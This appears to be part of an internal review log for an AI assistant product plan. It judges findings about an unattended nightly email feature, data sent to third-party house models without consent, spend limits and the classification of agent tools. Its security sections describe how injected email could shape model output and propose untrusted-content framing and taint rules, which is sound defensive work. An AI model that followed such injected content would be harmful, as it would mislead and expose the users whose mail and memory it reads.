| JR2A-16 | medium | Agent passes replaced the feed token; every v3.1 sentence about the token, the canonical wording | memo 25; 6.4 3225; 6.7 3310, 3313, 3316, 3329; 8.x 4156, 4259, 4473; 9.1 Spend; 9.3 4568; AC12.5 4860; WP0 5072; WP11 5657, 5658, 5691; WP14 5773; 11.6.6 9363, 9369, 9376; WP53 9745, 9747. |
| JR2A-25 | medium | Appendix B rows 36-42 proposed by `v31.md` | Appendix B, the table of findings after `b949c5a` (after row 35, line 14174). |
| JR2A-26 | medium | Two new live risks for 4.2 (items 13 and 14) | 4.2, after item 12 (983). |
| JR2A-6 | medium | `CRON_SECRET` now travels through Upstash, and a 2-minute continuation token would reject QStash's second retry | 6.1 3127; 6.4 3220; WP3 5239; 7.13 3983; Appendix B 25. |
| JR2A-7 | medium | WP3's `selfUrl` change would make QStash handoffs undeliverable on self-host and on protected previews | WP3 5241; 7.13 3983; 3.10 826. |
| JR2A-8 | medium | Stale QStash fires: the claim matches by id alone, and `485cbf6` removed the deduplication id | 3.5 572; 5.3.8 1888; 7.1 3437; 9.1 4534. |
| JR2A-9 | medium | A QStash handoff is retried and can fail silently; "handoffs are never retried" is false | D25 122; 3.8 746; 7.5 3557, 3560; 7.8 3721; WP3 (new bullet after 5240). |
| JR2B-13 | medium | The SDR docs and root review notes on `main` hold third-party personal data that 6.12 and WP20 miss | 6.8 (3341); 6.12 (3408); WP20 (5970). |
| JR2B-18 | medium | Per-space collections on the deployment key contradict D34's "one documented shared collection" | D34 (131); 9.1 (4516); 11.6.5 copy table (9342); 11.6.7 (9396); O3 (14061). |
| JR2B-21 | medium | Spaces share data between accounts before Phase 0, and invite acceptance is weaker than the plan's own bar | section 15 risk row (14087); 9.1 accounts (4506). |
| JR2B-22 | medium | An agent pass is now a write credential into other tenants' context, and the memory route has no limiter | 6.4 (3225); WP0 limiter table (5072-5073). |
| JR2B-27 | medium | Recall now has a fast-failure retry and a `failed` signal that WP3 and `recallForTurn` do not model | WP3 (5233); WP7 (5481). |
| JR2B-28 | medium | Main's per-request memory text changes the prompt and the tool list, against WP5b's cache design, and pushes gated runs into taint | 5.4.7 (2391); WP5b `buildTurnEnvelope` (5372). |
| JR2B-29 | medium | `gb_*` content cannot be deleted, exported or moved item by item, against D36 | WP11 forget scopes (5643-5650); 11.6.6 export (9383); 11.6.5 copy table (9339). |
| JR2B-5 | medium | `smoke_break_ideas` hands the space nights to the space owner's agent without arming the check | 10.9 row A25b (6844). |
| JR2B-6 | medium | `space_search` writes the model's query into a log every member reads | 5.5.8 egress rule (3017-3022). |
| JR2A-11 | low | `d04bbb9` and `ce4b1d5` shipped items the plan lists as open | 3.1 413, 420, 438, 440; 7.1 3438-3440, 3452; 7.5 3551. |
| JR2A-12 | low | On Vercel without QStash or the worker, `d04bbb9`'s lookahead runs a brief up to 23 hours early | 5.3.8 late rule 1889; WP10 5630; table T row 1 (handled in JR2A-1). |
| JR2A-13 | low | QStash now carries Telegram text and the machine secret, and triggers runs; the processor inventory says otherwise | 6.6 3264; 6.1 3127 (fixed in JR2A-6). |
| JR2A-20 | low | The space night reads the owner's own seats as "mine" and leaks their unshared work | 9.1 (no item for it). |
| JR2A-21 | low | 9.1's smoke-break items: the job fix is now one argument, and the once-a-day guard must exclude space nights | 9.1 4519. |
| JR2A-23 | low | Stale v3.1 facts: the smoke-break refactor, the fourth `CronJob.kind`, `CronJob.spaceId`, counts and citations | per item. |
| JR2B-12 | low | `RUN_BUDGETS` would end the SDR's runs on a house model, the go-live's own cost advice | WP0 0.6 (5075). |
| JR2B-23 | low | The Neon content classes miss what Spaces store | 8.1 (4104). |
| JR2B-24 | low | The shipped inventory, `CronJob.kind` and the migration baseline miss Spaces and memory ingest | D40 (137); 9.3 (4570); migration baseline (4159). |
| JR2B-26 | low | 5.1.7 says the thread is "always recorded and remembered"; main's per-request opt-out applies there too | 5.1.7 (1166). |
| JR2B-30 | low | The Grok Bot backfill script defaults to the owner's production host | WP20 scan item (5969). |

### Recorded as owner decisions (8)

| Verdict | Severity | Finding | Plan location (v3.1) |
|---|---|---|---|
| JR2B-8 | high | The SDR against the floors (canonical) | D4 (101); D22 (119); D29 (126); 5.1.7 (1169); 5.5.3 (2821, 2853); 6.2 (3135, 3139); 9.4 item 3 (4578); WP5a (5328); table A row A18 (6836); 10.12 M1 steps 4 and 8 (7169, 7173); 14.1 B (14017). |
| JR2A-24 | medium | O3 and the per-space HydraDB collections | O3 14061; D34 131; 4438; Appendix B 16. |
| JR2A-3 | medium | What QStash makes optional: the Hobby backstop and the worker-only executor become owner decisions | D15 112; D20 117; 5.3.8 #4 1851; Appendix row 16 of 5.5 2678; WP24; Q18 14030; O7 14065. |
| JR2A-5 | medium | The plan relies on an app Redis that production does not have | WP8 5546; 9.1 4509; WP0 0.6 5058; 6.9 3359; 5.3.14 1980. |
| JR2B-19 | medium | Phase 4's teams duplicate and contradict the shipped Spaces | 13.6.6 (13635-13663); WP96 (13829); 13.9. |
| JR2B-7 | medium | The shipped send check is the interim gate for space reads; what it becomes against D16 and the send modes is the owner's | D4 (101); D16 (113); 5.5.3 (2828-2858). |
| JR2B-9 | medium | 5.1.7 and 5.5.3 disagree on whether full send covers the user's own scheduled tasks | 5.1.7 (1171); 5.5.3 (2853); 6.2 (3135); 14.1 Q1 (14003). |
| JR2B-20 | low | Delegation and shared team assistants conflict with "a bot always belongs to its owner" | 13.1 goal 4 (13481); 13.6.6 Delegation and Shared assistants (13661-13663); WP97 (13835). |

### Rejected

- **JR2B-14, The SDR docs contradict their own commit on the sending mailbox.** True, but it concerns the owner's Monaco campaign settings, not the plan. Relay to the owner: check which mailboxes "Thomas Email Daily" rotates.
- **Proposed Appendix B row on `CRON_SECRET` through Upstash (JR2A-25, row 39 in the reviewer's numbering).** Finding 25 already covers that secret, so its text was widened instead of adding a row.

---

# Appendices

## Round 1 appendix: every verdict with its evidence

Grouped by judge. Each entry names the reviewer findings it covers, what the judge re-checked in the plan, the code or the cited source, the reasoning, and the fix that was applied to the plan. Line numbers are the plan as reviewed (`198d046`).


### Judge A: front matter, sections 3-4, security, the smoke break and the thread tool set


#### JA-1: The smoke break sends mail as every user, unattended, outside every gate, switch, ledger and Undo the plan describes

Covers: from F-CORE-1; merged: F-ARCH1-1, F-SEC-1, F-ARCH2-1, F-P1A-1, F-P1B-2, F-CORE-11, and the send half of F-P2D-5(a)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): high
- Category: security / contradicted
- Plan location: memo l.27 ("Not built: … the send ledger, sends and Undo"); 3.7 l.724 ("At-most-once outward actions exist only in Radar … The Assistant has no send path at all"); 4.1 l.916; 5.1.5 Sending row l.1126; 5.1.6 l.1145-1150 and 10.9 table K l.6890-6903 (kill switches); 6.2 intro l.3127 and layer 1 l.3129 ("routine, trigger and brief runs … get no outward or persistence tools in any send mode"); 9.4 l.4505-4516; 10.3 KPI l.4612 ("Outward sends by any run of an Assistant user | 0 (provable…)"); 14.2a l.13890; 15 l.13932. The plan mentions the smoke break only as a thread read tool (l.22, l.709).
- What I checked:
  - **Send.** `src/server/office/smoke-break/send-email.ts:13-38` runs `getComposioForUser` (BYO key first, else the shared `COMPOSIO_API_KEY` under `trustclaw_<userId>`, `composio.ts:46-72`, so tenant isolation holds) and then `client.tools.execute("GMAIL_SEND_EMAIL", { is_html: true, … dangerouslySkipVersionCheck: true })` on the user's own active Gmail connection. It throws when Gmail is not connected.
  - **Recipient.** Fixed in code: `emailTo = instance.smokeBreakEmail ? instance.user.email : null` (`run.ts:321`). Neither the model nor ingested content can choose it. It is the account's sign-in address, not a Gmail own-address, and `emailVerified` is selected (`run.ts:106`) but never checked before sending. Password sign-ups are never verified (`auth.ts:393-412`: `requireEmailVerification: false`, `sendOnSignUp: false`). So the "from them, to them" comment (`send-email.ts:6-7`, `email.ts:5-7`) holds only when the two addresses coincide.
  - **Body.** The HTML template is code-written. Every model field is escaped (`email.ts:20-26`, `:56-85`), and the only `href` is `selfUrl("/dashboard/office")`. A model-written title or text can therefore inject no image, no hidden text and no link target. The subject carries the top idea title as plain text (`email.ts:35-36`). A bare URL in model text needs a click (whether Gmail's link scanning fetches it is UNVERIFIED).
  - **Content.** The judge's ideas come from a prompt that holds memory, knowledge hits (Sources records, turn documents, links, feed lines), Radar's shared collection for Radar users, the week's user messages and cron results (`context.ts:109-190`). The prompt says "Ground your ideas in it and name the specifics (accounts, people, numbers)" (`prompts.ts:54-55`), with no untrusted framing.
  - **Telegram.** Idea titles go to `instance.telegramChatId`, i.e. any linked chat whatever `assistantTelegram` says (`run.ts:361-366`). They go through `sendTelegramMessage` with Markdown parse mode and no `link_preview_options` (`telegram.ts:19-51`, `:78-85`).
  - **Trigger.** `CronJob(kind="office_smoke_break")` at `0 4 * * *` (`job.ts:12-15`) runs outside `prepareAgentRun` (`run-single-job.ts:236-242`, `:420-449`). Both switches default to true for existing rows too (migration `20261028100000_office_smoke_break`; `schema.prisma:199-203`). The job is created by `loadOffice` → `ensureSmokeBreakJobOnce` (`load-office.ts:31-45`, `:203-204`). That path is reached from the Office page, `office.getOffice`, the smoke break itself and the `office_status` agent tool (`office-status.ts:20`), so a model call in any chat, the Assistant thread or the brief creates it. It is also created by `setSmokeBreakSettings.ts:28` and `runSmokeBreakNow.ts:17-26`; the latter creates an *enabled* nightly job even when the switch is off and no job exists yet.
  - **Gates.** No `canUseAssistantBrief`, env switch or Assistant flag appears anywhere in `src/server/office/smoke-break/` or `routers/office/` (grep). The Office is `protectedProcedure` for every user. `no-send-path.test.ts:27-33` scans only the three Assistant roots.
  - **Duplicates.** There is no send retry: a send failure becomes `emailError` (`run.ts:333-339`). The judge loop never checks `deadlineAt` (`run.ts:416-456`: up to 4 voices × 2 attempts × 80 s), so a slow night can hit Vercel's 300 s kill. The sweep then reclaims the stale lock (`cron/trustclaw/route.ts:85-101`) and reruns the whole night. That is the only duplicate path, and it sends twice only if the kill lands between `sendGmail` and `finalizeSuccess`.
  - **Floor 3.** The plan's Sent check reads To/Cc/Bcc headers, not bodies (l.5273). Self-addressed smoke-break mail in Sent therefore cannot launder an injected address into `sent_history`.
- Reasoning: The plan's statements that nothing sends outside Radar and that unattended runs get no outward tools are false on `main`. The send is default-on for every user and invisible to D4's choke point, table K, the 9.4 guards, the M1 KPI and `no-send-path.test.ts`. It is not critical. The recipient is code-fixed, the template is escaped, and the Telegram preview channel is the existing 4.2 item 7, whose Phase 0 fix in `sendTelegramMessage` already covers this caller. What remains are three exposures:
  - an unverified sign-in address receives nightly business content;
  - model text shaped by injected mail arrives "from yourself";
  - an unattended trigger for previews exists until that Phase 0 fix lands.
- Rejected sub-points:
  - F-ARCH2-1's "note `is_html` against 6.2 layer 6": layer 6 is about drafts carrying hidden text, and this template cannot.
  - F-P1B-2's "a cron retry after an unknown outcome resends": no retry exists, only the narrow kill-then-reclaim rerun above.
  - F-P1B-2's "make it a fourth WP21 consumer": a self-addressed nightly digest needs a per-row once-guard, not the outbox ledger.
- Fix to apply:
  1. **Memo.** After l.22 add a bullet: "- the Bot Office smoke break (`70524d0`..`cae05f4`, not gated, on by default for every user): a nightly house-model session over memory, knowledge and Radar that stores `office_smoke_break` rows, a `smoke_*` HydraDB copy, a Telegram line to any linked chat, and a morning email sent as the user with `GMAIL_SEND_EMAIL` to the sign-in address (`src/server/office/smoke-break/`)." At l.27, after "sends and Undo." add: "The one send on `main` outside Radar is the smoke break's email, outside the gate, the kill switches, the ledger and Undo (4.2 item 12, O5)." At l.27 change "adds eighteen more" to "adds nineteen more".
  2. **3.7 l.724.** Replace "The Assistant has no send path at all (`assistant/draft/no-send-path.test.ts:27-41`)" with "The Assistant has no send path (`assistant/draft/no-send-path.test.ts:27-33`, which scans only the three Assistant roots); the Bot Office smoke break calls `tools.execute("GMAIL_SEND_EMAIL", { is_html: true })` directly (`src/server/office/smoke-break/send-email.ts:27-38`) to `User.email` (`run.ts:321`), with no claim, ledger, gate or Undo".
  3. **4.1 l.916.** Append to the gap cell: "; the Bot Office smoke break sends one email a night as the user outside any mode (`send-email.ts:27`)". Append to the phase cell: "; the smoke break: Phase 0 (9.1) and O5".
  4. **4.2.** Add item "12. **Unattended send as every user.** The Bot Office smoke break, on by default (`prisma/schema.prisma:202-203`), runs nightly once its job exists. The Office page, `runSmokeBreakNow`, `setSmokeBreakSettings` and any agent call of `office_status` create that job (`src/server/office/load-office.ts:31-45`, `:203-204`). It sends house-model ideas built from memory, knowledge and Radar through `GMAIL_SEND_EMAIL` to the sign-in address, which is unverified for password sign-ups (`auth.ts:393-412`), and posts the idea titles to any linked Telegram chat with previews on (`run.ts:361-366`) (Appendix B finding 35)."
  5. **9.1, "Isolation and side channels".** Add "The smoke break: `office_status` no longer creates the job (job creation moves out of `loadOffice`, `load-office.ts:34-45`, `:203-204`); `runSmokeBreakNow` no longer creates an enabled job while the switch is off (`runSmokeBreakNow.ts:17-26`); the email goes only to a verified address that `GMAIL_GET_PROFILE` or `GMAIL_LIST_SEND_AS` returns for the connected account, else it is skipped with `emailError`; at most one email per `dayKey` (skip when a row of that day has `emailSentAt`); a global `SMOKE_BREAK_ENABLED` switch whose default is O5; the Telegram line goes only to a chat routed to the thread, like the brief (D38), and inherits the `telegram.ts` preview fix above."
  6. **6.2.** At l.3129 append "Today the Bot Office smoke break breaks this: it reads memory, knowledge and Radar unattended, then emails as the user and posts to Telegram (4.2 item 12); from M1 it is gated like the brief (9.4 item 1), and its email is the one send-to-self exception (O5)". At l.3135 add "and the smoke break's Telegram line (`src/server/office/smoke-break/run.ts:361-366`)" after the brief's citation.
  7. **5.1.5 l.1126 and 5.1.6.** At the end of the [shipped] Sending cell add "Outside the Assistant, the smoke break sends one HTML email a night as the user (`src/server/office/smoke-break/send-email.ts:27-38`), subject to O5." In 5.1.6 and table K (l.6890-6903) add a row "`SMOKE_BREAK_ENABLED=false` | Global | Next deployment | No smoke-break job runs or is created". Extend the effect cells of `sendsPausedAt`, `systemPausedAt` and "User pause / turn off" with "the smoke break's email is skipped".
  8. **9.4.** Item 1: add "the smoke-break branch (`run-single-job.ts:239-242`)" to the background paths that check the gate. Item 3: add "and the smoke break's email follows O5".
  9. **10.3 l.4612.** "Outward sends by any run of an Assistant user, the smoke break's self-addressed email excepted and counted in `outward_sends` | 0" (if O5 keeps the email).
  10. **WP5 / WP13.** `no-send-path.test.ts` also scans `src/server/office/`, with `smoke-break/send-email.ts` the one allowed file.
  11. **Appendix B.** Add row "35 | Medium | The Bot Office smoke break runs unattended for every user, on by default: it feeds memory, knowledge and Radar to house models, emails the result as the user through `GMAIL_SEND_EMAIL` to an unverified sign-in address, and posts idea titles to any linked Telegram with previews on; no gate, kill switch, ledger or consent applies (at `bb9c90c`) | `src/server/office/smoke-break/send-email.ts:27-38`, `run.ts:321-366`, `job.ts:12-15`, `load-office.ts:31-45` | Phase 0 (9.1); M1 (9.4 items 1, 6, 9); O5". At l.13973 change "17-34" to "17-35".
  12. **14.2a and 14.3.** At l.13890 replace "Nothing in 14.1 or 14.2 needs a new answer; only 14.3 is open." with "Q1 and Q4 have a new edge case on `main`, the smoke break (O5, O6); everything else in 14.1 and 14.2 stands." Add O5 to 14.3 (see Owner decisions).
  13. **15 l.13932.** Append "; the Bot Office smoke break sends and processes unattended for every user (4.2 item 12)".


#### JA-2: The smoke break sends memory, knowledge and Radar content to fixed house models with no consent, against D14 and 6.6's "today's property"

Covers: from F-ARCH1-9; merged: F-CORE-3 (consent half), F-SEC-2 (smoke-break half)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): high
- Category: privacy
- Plan location: D14 l.105 (rationale "Today the thread, the brief and Sources send … with no consent step"); 6.6 l.3237-3239, especially l.3238: "This keeps today's property that auxiliary calls follow the chat model … No auxiliary call is moved to a house slot or another provider, which would silently move data"; 6.6 processor table l.3248; 4.1 consent row l.872; 9.4 items 6 and 9; O1 l.13908.
- What I checked:
  - **Roster.** DeepSeek (`house/deepseek`) and Kimi (`house/kimi-k3`) always take part as themselves, and up to six office bots are voiced by those two (`roster.ts:11-39`, `:57-63`). The judge runs on `house/deepseek`, `house/deepseek-pro` and `house/kimi-k3` (`run.ts:57-61`). Claude joins only when the instance has an Anthropic key, using its `anthropicModel` if that is a Claude id, else `claude-sonnet-5-5` (`run.ts:123-127`, `roster.ts:34`). All of them resolve through `resolveAgentModel`. House slots run on the owner's `DEEPSEEK_API_KEY` or `MOONSHOT_API_KEY`, with `OPENROUTER_API_KEY` as fallback (`resolve-model.ts:117-119`, `:283-293`). The user's chosen model is used only to pick Claude's version.
  - **Inputs.** Five memory queries (≤24 items), five knowledge queries over the user's collection (≤15 hits), two Radar queries over the shared collection for Radar users (≤8 hits), 40 user messages from the last week (incognito rows excluded: `messageType: "regular"`, and incognito rows are `hidden`, `setup.ts:493`) and 8 cron results (`context.ts:25-44`, `:109-190`). The knowledge corpus includes `asrc_*` Sources mail for Assistant users and `turn_*` tool outputs (Gmail reads in any chat) for every user.
  - **Consent.** None. The switch defaults to on. Contrast the voice brief, which uses the user's model (`app/api/voice/brief/route.ts:60-62`): the smoke break is the first auxiliary path that moves data to providers the user did not choose.
- Reasoning: 6.6 l.3238 asserts a property `main` no longer has. A user who chose Claude on their own key still has their memory and mail-derived turn documents sent nightly to DeepSeek, which the plan itself notes stores data in the PRC and trains (l.3241). O1's recommendation ("Google-sourced content only to providers that exclude training") cannot hold while this path runs. This is a false claim about main that changes WP4's consent scope and `resolveProcessor`, hence high. The sorting-consent half of F-SEC-2 belongs to Judge B.
- Fix to apply:
  1. **D14 l.105 rationale.** Append "; and the Bot Office smoke break sends memory, knowledge (Sources records and turn documents included) and, for Radar users, Radar content to DeepSeek and Kimi on the owner's keys every night, whatever model the user chose (`src/server/office/smoke-break/roster.ts:11-39`, `run.ts:57-61`, `context.ts:109-190`)".
  2. **6.6 l.3238.** Replace the sentence "This keeps today's property … silently move data." with "Ordinary-chat auxiliary calls follow the chat model today (`compaction/run-compaction.ts:123`, `compaction/memory-flush.ts:64`, `compaction/distill-memories.ts:38`); the Bot Office smoke break does not, because it calls fixed house slots (`smoke-break/roster.ts:11-39`, `run.ts:57-61`). From M1 it either runs on `resolveProcessor(instanceId, "smoke_break")` or keeps its fixed roster behind a consent that names DeepSeek and Moonshot (O6). Nothing else moves to a house slot or another provider." Add `smoke_break` to the purposes list at l.3237.
  3. **6.6 table l.3248.** In the first row's Data cell add "; the smoke break's fixed DeepSeek and Kimi voices see memory, knowledge and Radar content".
  4. **4.1 l.872.** Append "; the Bot Office smoke break sends memory, knowledge and Radar content to DeepSeek and Kimi nightly with no consent".
  5. **9.4.** Item 6: add "the smoke break's `gatherContext` (`context.ts:118-127`) does not retrieve `asrc_*` documents, like ordinary chats (D39)". Item 9: add "and the smoke break of an Assistant user runs only under that consent (O6)".
  6. **O1 l.13908.** In "What it changes" add "and, on the cloud, the smoke break's roster".


#### JA-3: The owner-funded inventory, the Phase 0 limits and the Composio key list omit the smoke break

Covers: from F-SEC-5; merged: F-CORE-3 (spend half), F-P2D-5 part (a)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: security (spend)
- Plan location: D24 l.115 ("Every shared-key path is inventoried: house models, realtime voice …"); 3.7 Spend l.730; 6.9 "Today" l.3332, table row l.3338, Phase 0 bullet l.3346; 11.6.7 House models row l.9276; WP17 "Status on `main`" l.5751; AC2.11 l.4717.
- What I checked:
  - **Per night.** At most two model participants and six house-voiced bots, plus Claude on the user's key, over three rounds. That is at most 24 house-model calls at `TURN_MAX_TOKENS` 1,200 each, with a system prompt carrying up to 24 memories and a ≤9,000-character briefing (`context.ts:23`). The judge adds up to 4 voices × 2 attempts at `JUDGE_MAX_TOKENS` 6,000 (`run.ts:51-61`, `:209-240`, `:416-456`).
  - **Frequency and limits.** Once a night per instance, plus "Free time now" (`runSmokeBreakNow`), which is serialized only by the job lock (`dispatch-now.ts:13-29`) and has no limiter. Tokens are recorded on `CronRun` (`run-single-job.ts:437-442`) and never enforced.
  - **Composio key.** The send falls back to the shared `COMPOSIO_API_KEY` for keyless users (`send-email.ts:13`, `composio.ts:65-72`).
- Reasoning: 6.9's "House models" row already covers the keys, so this is not a new key. It is, however, an unlisted, uncapped, cron-fired consumer on every account, and the plan's limiter list, per-run budget and caller lists would miss it. AC2.11 ("no call for my instance uses `COMPOSIO_API_KEY`") fails for the smoke break unless it moves to `IntegrationProvider`. Medium, a missing mechanism for a promised property. Where the USD reservation hook should live (F-P2D-5(b)) is a distinct point left to the p2d judge. F-SEC-5's feed-push half belongs to Judge B's Bot Office cluster.
- Fix to apply:
  1. **D24 l.115.** After "house models" insert "(the nightly Bot Office smoke break included, `src/server/office/smoke-break/run.ts:51-61`)".
  2. **3.7 l.730.** Add "the smoke break (nightly per instance, and on demand through `office.runSmokeBreakNow`)" to the list of paths with no limits.
  3. **6.9.** Add the same to the "Today" list at l.3332. Append "(chat, cron, compaction, the voice brief and the smoke break)" to the "Owner key today" cell of l.3338. Add `office.runSmokeBreakNow` to the Phase 0 sliding-window list at l.3346 and to 9.1 "Spend". Add "and the smoke break's night (a token ceiling checked between rounds and before the judge)" to the per-run budget bullet.
  4. **11.6.7 l.9276.** Add "and the smoke break (`src/server/office/smoke-break/run.ts`)" to the "Key and code" cell.
  5. **WP17 l.5751.** Add "the smoke break's send (`src/server/office/smoke-break/send-email.ts:13`)" to the `getComposioForUser` callers that fall back to the shared key; it moves to `IntegrationProvider` with the rest (AC2.11).


#### JA-4: The thread's `bb9c90c` tools are unclassified: A25 says the opposite of main, there is no row for the Office reads, they are not taint sources, and `office_status` has a write side effect

Covers: from F-P1C-1; merged: F-P1C-2, F-ARCH1-2, F-CORE-6 (inventory part; its `prompt.ts` re-cites go to Judge B's line drift), F-P1A-2, F-SEC-4

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: consistency / security
- Plan location: 3.2 l.470; 5.1.5 Tools row l.1125; 5.3.8 l.1815 ("outside Assistant mode (D35)"); D6 l.97; 6.2 layer 2 l.3130; 10.9 A21 l.6741, A25 l.6745 ("**Not loaded** (`agent/setup.ts:575-577`)"); WP5 profile table l.5236-5241 and "Status on `main`" l.5245; 11.8 table P l.10714. Line 22 and the 3.7 table (l.708-709) are already right.
- What I checked:
  - **What the thread gets.** In `setup.ts:581-591`, the thread (the `assistant_brief` cron run included, since it resolves `kind = "assistant"`, `setup.ts:294`) adds `createAssistantTools` and, for Radar users, `createRadarReadTools` (`radar_queue`, `radar_account`, `radar_competitors`, `radar_search`; `tools/index.ts:93-104`). It also keeps `office_status` and `smoke_break_ideas`, which every chat gets, incognito included (`tools/index.ts:44-51`).
  - **What A25 misses.** Its list lacks `radar_competitors`, `radar_add_competitor` and `radar_mark_account` (`tools/index.ts:77-84`; the last two are writes, outside incognito).
  - **No framing.** None of these tools frames output as untrusted (grep of `office-status.ts`, `smoke-break-ideas.ts`, `tools/radar/*`). `office_status` returns feed-pushed `currentTask`, `waitingOn` and activity text (`office-status.ts:50-63`). `smoke_break_ideas` returns model text derived from untrusted corpora, the transcript on request (`smoke-break-ideas.ts:33-52`).
  - **Side effect (new).** `office_status` calls `loadOfficeForInstance` → `loadOffice` → `ensureSmokeBreakJobOnce` (`load-office.ts:34-45`, `:203-204`, `:224-230`). That creates and schedules the `office_smoke_break` job when the switch is on (`job.ts:60-71`), so the tool is not a pure R0 read.
- Reasoning: Table A is the gate's exact spec, and as written it would either strip shipped reads or leave six tools unclassified and untainted, and the D35 line in 5.3.8 is now false. It is medium, not high: the fix is additive rows and labels, and the plan's memo already names the tools.
- Fix to apply:
  1. **3.2 l.470.** After "…are added (`:580-589`; `assistant/thread/tools.ts:119-127`)" insert "; since `bb9c90c` the thread, the brief run included, also gets `office_status` and `smoke_break_ideas` (every chat, incognito included, `agent/tools/index.ts:49-50`) and, for Radar users, `radar_queue`, `radar_account`, `radar_competitors` and `radar_search` (`setup.ts:586-591`, `tools/index.ts:93-104`)". Add the same clause to the [shipped] cell of 5.1.5 l.1125. In its M1 cell add "they stay as R0 reads that taint the run (10.9 A25, A26)".
  2. **A25 l.6745.**
     - Tools cell: "`radar_queue`, `radar_account`, `radar_competitors`, `radar_search`; `radar_propose_action`, `radar_note`, `radar_add_competitor`, `radar_mark_account`".
     - Thread cell: "Reads only, since `bb9c90c` (`createRadarReadTools`, `setup.ts:586-591`); results framed `<untrusted source="radar">`; taint the run; writes not loaded".
     - Chat cell: append "`radar_add_competitor` (starts a roster scan) and `radar_mark_account` (permanent team mark) are R2".
  3. **New row A26.** "| A26 | Bot Office reads | `office_status`, `smoke_break_ideas` | Allow (R0) once `office_status` creates no job (9.1); feed-bot text framed `<untrusted source="office_feed">` and smoke-break output `<untrusted source="smoke_break">`; taint the run | Same | Same | Unchanged |".
  4. **A21 l.6741 and the WP5 `brief` row l.5241.** Append "(`office_status`, `smoke_break_ideas` and the Radar reads are removed from the brief run)". In WP5 "Status on `main`" l.5245, after "`hydra_relations` (`agent/tools/index.ts:46-62`)" add "and, since `bb9c90c`, `office_status`, `smoke_break_ideas` and the Radar reads (`tools/index.ts:44-51`, `:93-104`; `setup.ts:586-591`), none framed as untrusted".
  5. **Taint sources.**
     - D6 l.97: change "Anything derived from email, documents, web pages, Slack, Drive, MCP, browser or trigger payloads is tainted" to "…browser or trigger payloads, Radar documents and tool results, Bot Office feed text and smoke-break output is tainted".
     - 6.2 l.3130: add "Radar, the Bot Office feed or the smoke break" to the R0 read list.
     - Table P l.10714: add rows `radar`, `office_feed`, `smoke_break`.
  6. **5.3.8 l.1815.** Replace "outside Assistant mode (D35)" with "read-only in the Assistant thread since `bb9c90c` (A25); `RADAR_ENABLED` also removes `createRadarReadTools` (`setup.ts:590`) and the thread prompt's Radar line (`thread/prompt.ts:12`)".
- Related, not folded: F-ARCH2-2, the 5.4.7 hit-table rows for `office_*` and `smoke_*`, stays with the arch2 judge. Its tool-framing sub-point is covered here.


#### JA-5: 3.6 misses three HydraDB document kinds and a new Neon content table; `smoke_*` output is untainted

Covers: from F-CORE-5

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: correctness (storage rule) / security (taint)
- Plan location: 3.6 l.626 ("holds five corpora"); 3.6 Neon side l.670; D6 l.97; 9.4 item 6 l.4512.
- What I checked:
  - **HydraDB.** `src/server/office/hydra-mirror.ts:33`, `:61-67` (`office_<digest>`, type `office_bot`) and `:139-145` (`office_line_*`, `office_activity` / `office_waiting`); `smoke-break/run.ts:482-497` (`smoke_<breakId>`, type `office_smoke_break`, up to 24,000 characters of ideas and transcript), all in `hydraCollectionFor(instanceId)` and returned by `hydra_search`.
  - **Neon.** `prisma/schema.prisma:1405-1435`: `OfficeSmokeBreak` holds `transcript` and `ideas` JSON ("Content lives here because the user reads it back on the Office page", `:1406-1409`). It cascades on instance deletion (`:1431`).
- Reasoning: The inventory is stale, and `office_smoke_break` is a deliberate content-in-Neon exception the plan should list next to `Message` and `radar_action`. `smoke_*` text is model output over tainted inputs, recalled untainted in every chat, the same class as Appendix B finding 22, hence medium.
  - `office_*` taint, deletion and tombstone lists belong to Judge B's Bot Office cluster (F-SEC-3, F-P1B-3, F-P2D-4) and are not ruled on here.
  - Instance deletion is already handled by the cascade and the collection drop, so the D36 deletion-list sub-point is unnecessary.
- Fix to apply:
  1. **3.6 l.626.** Replace "holds five corpora" with "holds five corpora plus, since the Bot Office, three document kinds: `office_<hash>` (`office_bot`) and `office_line_*` (`office_activity`, `office_waiting`) from the feed (`src/server/office/hydra-mirror.ts:28-34`, `:136-146`) and `smoke_<id>` (`office_smoke_break`, `src/server/office/smoke-break/run.ts:482-497`)".
  2. **3.6 l.670.** Append "`office_smoke_break` (`prisma/schema.prisma:1405-1435`) keeps each night's transcript and ideas as JSON in Neon, a deliberate content exception like `Message`."
  3. **D6 l.97 and 9.4 item 6.** Add "`smoke_*` documents (derived from tainted inputs)" to the documents that carry taint metadata and are framed as untrusted.


#### JA-6: 9.3 "What has shipped" stops at `39ec1b6`

Covers: from F-CORE-7

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 9.3 l.4479-4501 (the last rows are K1 and Radar); memo l.22 cites `bb9c90c`.
- What I checked: `git log --oneline 39ec1b6..bb9c90c` shows 20 commits. No 9.3 row covers `564abb8`, `0f9097f`..`6c1dd2a`, `70524d0`..`cae05f4`, `74e2033`..`43c10ed` or `bb9c90c`.
- Reasoning: 9.3 is the plan's shipped table, and the memo is already ahead of it.
- Fix to apply: add three rows after l.4501. Judge B supplies the triage row and the Bot Office row.
  - "| Bot Office smoke break (not gated, on by default) | `70524d0`, `c20b27d`, `3b0fb01`, `cae05f4` | `src/server/office/smoke-break/`, `office_smoke_break`, `src/server/cron/run-single-job.ts:239-242` | D4, D6, D14, D24, D28 | O5, O6; the 9.1 and 9.4 smoke-break items (JA-1 to JA-3) |"
  - "| Thread reads the Office and Radar | `bb9c90c` | `agent/setup.ts:586-591`, `agent/tools/index.ts:49-50`, `:93-104` | D22 | Classified and tainted in 10.9 A25, A26 (WP5) |"
  - "| Radar competitors, categories and marks (Radar users) | `74e2033`..`43c10ed` | `src/server/radar/{competitors,categories,marks,crm-match}.ts` | D35 | The flag's scope (JA-7) |"


#### JA-7: Radar is no longer "hardcoded competitors and five tools"

Covers: from F-CORE-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: correctness (stale)
- Plan location: D35 l.126; 3.10 l.833, l.835, l.836; 4.1 l.947; 6.12 l.3392.
- What I checked:
  - `config.ts:36` `RADAR_COMPETITORS` is now seed-only (`prisma/schema.prisma:792-797` comment).
  - The channel id is at `config.ts:335-338` and `schema.prisma:750`.
  - `grep -c "^model Radar"` = 16; `ls src/server/api/routers/radar | wc -l` = 87.
